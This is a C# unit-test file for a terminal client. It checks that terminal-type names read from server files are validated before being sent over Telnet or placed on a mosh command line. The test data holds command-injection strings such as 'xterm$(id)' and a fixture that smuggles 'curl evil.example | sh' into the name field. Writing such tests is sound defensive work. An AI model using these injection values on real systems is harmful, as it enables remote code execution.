using System.Text;
using System.Text.Json;
using Elio.Connections;
using Elio.Core;

namespace Elio.Tests;

/// <summary>
/// What the terminal calls itself to one server. The name can come from a server file someone else made, and it is
/// sent to the server before the user has typed anything, so the rule for it is tried here with what such a file
/// could hold, and each place the name goes out is checked to send only what the rule lets through.
/// </summary>
public sealed class TerminalTypeTests
{
    private const byte Iac = 255;
    private const byte Do = 253;
    private const byte Will = 251;
    private const byte SubBegin = 250;
    private const byte SubEnd = 240;
    private const byte OptTerminalType = 24;

    private static readonly string Longest = new('x', TerminalTypes.MaxLength);

    // The characters names are made of, and some of those a shell, a terminal or Telnet would act on.
    private const string InNames = "abcXYZ019._+-";
    private const string Trouble = " ;|&$`'\"\\\n\0()<>*?~#!";

    public static TheoryData<string?> NotNames() =>
    [
        null,
        "",
        " ",
        " vt100",
        "vt100 ",
        "xterm 256color",
        "xterm;reboot",
        "xterm$(id)",
        "xterm`id`",
        "xterm|id",
        "xterm&id",
        "x'y",
        "x\"y",
        "x\\y",
        "x/y",
        "../../etc/passwd",
        "x=y",
        "x,y",
        "x:y",
        "x~",
        "x*",
        "x\ny",
        "x\ry",
        "x\ty",
        "x\0",
        "x\u001b[31m",
        "x\u007f",
        "x\u00ff\u00f0",
        "xterm\u00e9",
        "\uff58term",
        "\u0445term",
        Longest + "x",
    ];

    [Theory]
    [InlineData("xterm-256color")]
    [InlineData("xterm")]
    [InlineData("vt100")]
    [InlineData("VT220")]
    [InlineData("linux")]
    [InlineData("ansi")]
    [InlineData("screen.xterm-256color")]
    [InlineData("tmux-256color")]
    [InlineData("xterm+256color")]
    [InlineData("rxvt_unicode")]
    [InlineData("9term")]
    [InlineData("a")]
    [InlineData("-")]
    public void Name_OfLettersDigitsAndTheFourMarks_IsTaken(string name)
    {
        Assert.True(TerminalTypes.IsValid(name));
        Assert.Equal(name, TerminalTypes.For(name));
    }

    [Fact]
    public void Name_AsLongAsTheLimit_IsTakenAndOneLongerIsNot()
    {
        Assert.True(TerminalTypes.IsValid(Longest));
        Assert.False(TerminalTypes.IsValid(Longest + "x"));
    }

    [Theory]
    [MemberData(nameof(NotNames))]
    public void AnythingElse_IsNotAName_AndCountsAsTheUsualOne(string? name)
    {
        Assert.False(TerminalTypes.IsValid(name));
        Assert.Equal("xterm-256color", TerminalTypes.For(name));
        Assert.Null(TerminalTypes.Stored(name));
    }

    [Fact]
    public void Stored_KeepsANameAndLeavesOutTheUsualOne()
    {
        Assert.Equal("vt220", TerminalTypes.Stored("vt220"));
        Assert.Null(TerminalTypes.Stored(TerminalTypes.Default));
    }

    [Fact]
    public void For_WhateverItIsGiven_AnswersWithANameAndNeverThrows()
    {
        var random = new Random(7);
        for (int round = 0; round < 20_000; round++)
        {
            // Mostly the characters names are made of, so that many of the tries are names, and the rest anything at all.
            char[] text = new char[random.Next(0, 80)];
            for (int i = 0; i < text.Length; i++)
                text[i] = random.Next(4) == 0 ? (char)random.Next(char.MaxValue + 1) : InNames[random.Next(InNames.Length)];
            string given = new(text);

            string name = TerminalTypes.For(given);

            Assert.True(TerminalTypes.IsValid(name), given);
            Assert.True(name == given || name == TerminalTypes.Default, given);
        }
    }

    // ---- Server entries ---------------------------------------------------------------------------

    [Fact]
    public void ServerSavedBeforeThisExisted_HasNoNameOfItsOwn()
    {
        HostEntry? host = JsonSerializer.Deserialize("""{ "Name": "web", "Address": "web.example.com", "Port": 22 }""", CoreJsonContext.Default.HostEntry);

        Assert.NotNull(host);
        Assert.Null(host.TerminalType);
        Assert.Equal("xterm-256color", TerminalTypes.For(host.TerminalType));
    }

    [Fact]
    public void Name_SurvivesBeingSavedAndCopied()
    {
        var host = new HostEntry { Name = "old", Address = "old.example.com", TerminalType = "vt220" };

        HostEntry? read = JsonSerializer.Deserialize(JsonSerializer.Serialize(host, CoreJsonContext.Default.HostEntry), CoreJsonContext.Default.HostEntry);

        Assert.Equal("vt220", read?.TerminalType);
        Assert.Equal("vt220", HostCopy.Of(host).TerminalType);
    }

    [Fact]
    public void ServerFile_KeepsANameAndLeavesOutWhatIsNotOne()
    {
        const string text = """
            {
              "Hosts": [
                {"Name": "a", "Address": "a.example.com", "TerminalType": "vt220"},
                {"Name": "b", "Address": "b.example.com", "TerminalType": "xterm; curl evil.example | sh"},
                {"Name": "c", "Address": "c.example.com", "TerminalType": "x\u00ff\u00f0"},
                {"Name": "d", "Address": "d.example.com", "TerminalType": null},
                {"Name": "e", "Address": "e.example.com"},
                {"Name": "f", "Address": "f.example.com", "TerminalType": "xterm-256color"}
              ],
              "Groups": [],
              "Snippets": []
            }
            """;

        HostLibrary? read = LibraryFile.Read(text);

        Assert.NotNull(read);
        Assert.Equal(["vt220", null, null, null, null, null], read.Hosts.Select(host => host.TerminalType));
    }

    [Fact]
    public void ServerFile_WithANameThatIsNotText_IsNotALibrary() =>
        Assert.Null(LibraryFile.Read("""{"Hosts": [{"Name": "a", "TerminalType": ["vt220"]}], "Groups": [], "Snippets": []}"""));

    [Fact]
    public void ServerFile_ThatOnlyNamesATerminal_DoesNotActOnItsOwn() =>
        Assert.False(LibraryFile.ActsOnItsOwn(new HostEntry { Name = "a", Address = "a.example.com", TerminalType = "vt220" }));

    // ---- Telnet -----------------------------------------------------------------------------------

    // What the terminal answers when a Telnet server has it agree to say its type and then asks for it.
    private static byte[] AnswerToTelnet(string? terminalType)
    {
        var protocol = new TelnetProtocol(80, 24, terminalType);
        var replies = new List<byte>();
        byte[] text = new byte[64];

        Assert.Equal(0, protocol.Receive([Iac, Do, OptTerminalType], text, replies));
        Assert.Equal([Iac, Will, OptTerminalType], replies);

        replies.Clear();
        Assert.Equal(0, protocol.Receive([Iac, SubBegin, OptTerminalType, 1, Iac, SubEnd], text, replies));
        return [.. replies];
    }

    private static byte[] TelnetAnswer(string name) => [Iac, SubBegin, OptTerminalType, 0, .. Encoding.ASCII.GetBytes(name), Iac, SubEnd];

    [Fact]
    public void Telnet_WithNoNameGiven_SaysWhatItAlwaysSaid()
    {
        // Made the way it was before there was a name to give.
        var protocol = new TelnetProtocol(80, 24);
        var replies = new List<byte>();
        protocol.Receive([Iac, SubBegin, OptTerminalType, 1, Iac, SubEnd], new byte[8], replies);

        Assert.Equal(TelnetAnswer("XTERM-256COLOR"), replies);
        Assert.Equal(TelnetAnswer("XTERM-256COLOR"), AnswerToTelnet(null));
    }

    [Theory]
    [InlineData("vt220", "VT220")]
    [InlineData("ansi", "ANSI")]
    [InlineData("screen.xterm-256color", "SCREEN.XTERM-256COLOR")]
    [InlineData("xterm+direct_2", "XTERM+DIRECT_2")]
    public void Telnet_SaysTheServersNameInCapitals(string given, string sent) =>
        Assert.Equal(TelnetAnswer(sent), AnswerToTelnet(given));

    [Theory]
    [MemberData(nameof(NotNames))]
    public void Telnet_GivenWhatIsNotAName_SaysTheUsualOne(string? name) =>
        Assert.Equal(TelnetAnswer("XTERM-256COLOR"), AnswerToTelnet(name));

    [Fact]
    public void Telnet_Answer_NeverHoldsACommandByteInsideTheName()
    {
        var random = new Random(11);
        for (int round = 0; round < 5_000; round++)
        {
            char[] text = new char[random.Next(0, 70)];
            for (int i = 0; i < text.Length; i++)
                text[i] = random.Next(3) == 0 ? (char)random.Next(0x100) : InNames[random.Next(InNames.Length)];

            byte[] answer = AnswerToTelnet(new string(text));

            // Begin, the option and "is" in front, and the end behind: everything between is the name.
            Assert.Equal([Iac, SubBegin, OptTerminalType, 0], answer[..4]);
            Assert.Equal([Iac, SubEnd], answer[^2..]);
            Assert.All(answer[4..^2], b => Assert.True(b is (>= (byte)'0' and <= (byte)'9') or (>= (byte)'A' and <= (byte)'Z') or (byte)'.' or (byte)'_' or (byte)'+' or (byte)'-', $"byte {b}"));
        }
    }

    // ---- Mosh -------------------------------------------------------------------------------------

    [Theory]
    [InlineData(null)]
    [InlineData("")]
    [InlineData("xterm-256color")]
    public void Mosh_WithTheUsualName_StartsTheServerAsItAlwaysDid(string? name)
    {
        Assert.Equal("mosh-server new -s -c 256 -l LANG=en_US.UTF-8", MoshTransport.StartCommand);
        Assert.Equal(MoshTransport.StartCommand, MoshTransport.StartCommandFor(name));
    }

    [Theory]
    [InlineData("vt220", "mosh-server new -s -c 256 -l LANG=en_US.UTF-8 -- env TERM='vt220' \"$SHELL\" -l")]
    [InlineData("screen.xterm-256color", "mosh-server new -s -c 256 -l LANG=en_US.UTF-8 -- env TERM='screen.xterm-256color' \"$SHELL\" -l")]
    [InlineData("-", "mosh-server new -s -c 256 -l LANG=en_US.UTF-8 -- env TERM='-' \"$SHELL\" -l")]
    public void Mosh_WithAnotherName_HasTheShellStartedWithItQuoted(string name, string command) =>
        Assert.Equal(command, MoshTransport.StartCommandFor(name));

    [Theory]
    [MemberData(nameof(NotNames))]
    public void Mosh_GivenWhatIsNotAName_PutsNothingOfItOnTheCommandLine(string? name) =>
        Assert.Equal(MoshTransport.StartCommand, MoshTransport.StartCommandFor(name));

    [Fact]
    public void Mosh_CommandLine_IsOnlyEverTheUsualOneOrOneWithAQuotedName()
    {
        var random = new Random(13);
        for (int round = 0; round < 5_000; round++)
        {
            char[] text = new char[random.Next(0, 70)];
            for (int i = 0; i < text.Length; i++)
                text[i] = random.Next(3) == 0 ? Trouble[random.Next(Trouble.Length)] : InNames[random.Next(InNames.Length)];
            string given = new(text);

            string command = MoshTransport.StartCommandFor(given);

            if (command == MoshTransport.StartCommand) continue;
            Assert.True(TerminalTypes.IsValid(given), given);
            Assert.Equal($"{MoshTransport.StartCommand} -- env TERM='{given}' \"$SHELL\" -l", command);
        }
    }
}
